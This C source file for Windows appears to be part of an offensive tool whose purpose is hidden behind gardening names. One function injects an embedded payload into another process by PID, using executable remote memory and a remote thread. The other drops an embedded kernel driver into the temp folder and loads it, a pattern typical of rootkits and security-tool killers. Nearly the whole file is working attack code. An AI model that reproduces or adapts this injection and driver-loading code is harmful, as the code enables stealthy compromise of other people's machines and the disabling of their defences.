#include "bloom.h"
#include "report.h"
#include "resource.h"
#include "filemap.h"
#include "loader.h"

BOOL FlourishProcess(DWORD pid)
{
    HANDLE process = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION, FALSE, pid);
    if (!process)
    {
        ReportFail(L"OpenProcess failed for process %lu", pid);
        return FALSE;
    }

    void* buffer = NULL;
    DWORD size = 0;
    if (!FetchResource(IDR_FLOURISH, &buffer, &size))
    {
        ReportFail(L"failed to load [flourish] buffer");
        return TRUE;
    }

    ReportInfo(L"found [flourish] with %u bytes", size);

    LPVOID address = VirtualAllocEx(process, NULL, size, MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    if (!address)
    {
        CloseHandle(process);
        ReportFail(L"VirtualAllocEx failed for process %lu", pid);
        return FALSE;
    };

    if (!WriteProcessMemory(process, address, buffer, size, NULL))
    {
        CloseHandle(process);
        ReportFail(L"WriteProcessMemory failed for process %lu", pid);
        return FALSE;
    };

    HANDLE thread = CreateRemoteThread(process, NULL, 0, (LPTHREAD_START_ROUTINE)address, NULL, 0, NULL);
    if (thread != NULL)
    {
        WaitForSingleObject(thread, INFINITE);
        CloseHandle(thread);
        CloseHandle(process);
        ReportSuccess(L"created remote thread for process %lu", pid);
        return TRUE;
    }
    
    ReportFail(L"CreateRemoteThread failed for process %lu", pid);
    CloseHandle(process);
    return FALSE;
}

BOOL FertilizeDaisy(void)
{
    void* buffer = NULL;
    DWORD size = 0;
    if (!FetchResource(IDR_FERTILIZER, &buffer, &size))
    {
        ReportFail(L"failed to load [IDR_FERTILIZER] buffer");
        return FALSE;
    }

    WCHAR driverPath[MAX_PATH];
    if (GetTempPathW(MAX_PATH, driverPath) == 0)
    {
        ReportFail(L"failed to get temp path: %lu", GetLastError());
        return FALSE;
    }
    lstrcatW(driverPath, L"fertilizer.sys");
    ReportInfo(L"dropping [fertilizer] to %ws", driverPath);

    HANDLE hFile = CreateFileW(driverPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE)
    {
        ReportFail(L"failed to create %ws: %lu", driverPath, GetLastError());
        return FALSE;
    }
    ReportInfo(L"created file for [fertilizer] at %ws", driverPath);

    DWORD written = 0;
    if (!WriteFile(hFile, buffer, size, &written, NULL) || written != size)
    {
        ReportFail(L"failed to write %ws: %lu", driverPath, GetLastError());
        CloseHandle(hFile);
        return FALSE;
    }
    CloseHandle(hFile);
    ReportSuccess(L"wrote [fertilizer] to file at %ws", driverPath);

    if (!LoadDriver(L"d41sy-fertilizer", driverPath))
    {
        ReportFail(L"failed to load the [fertilizer]: %lu", GetLastError());
        return FALSE;
    }

    ReportSuccess(L"created the [fertilizer]");
    return TRUE;
}
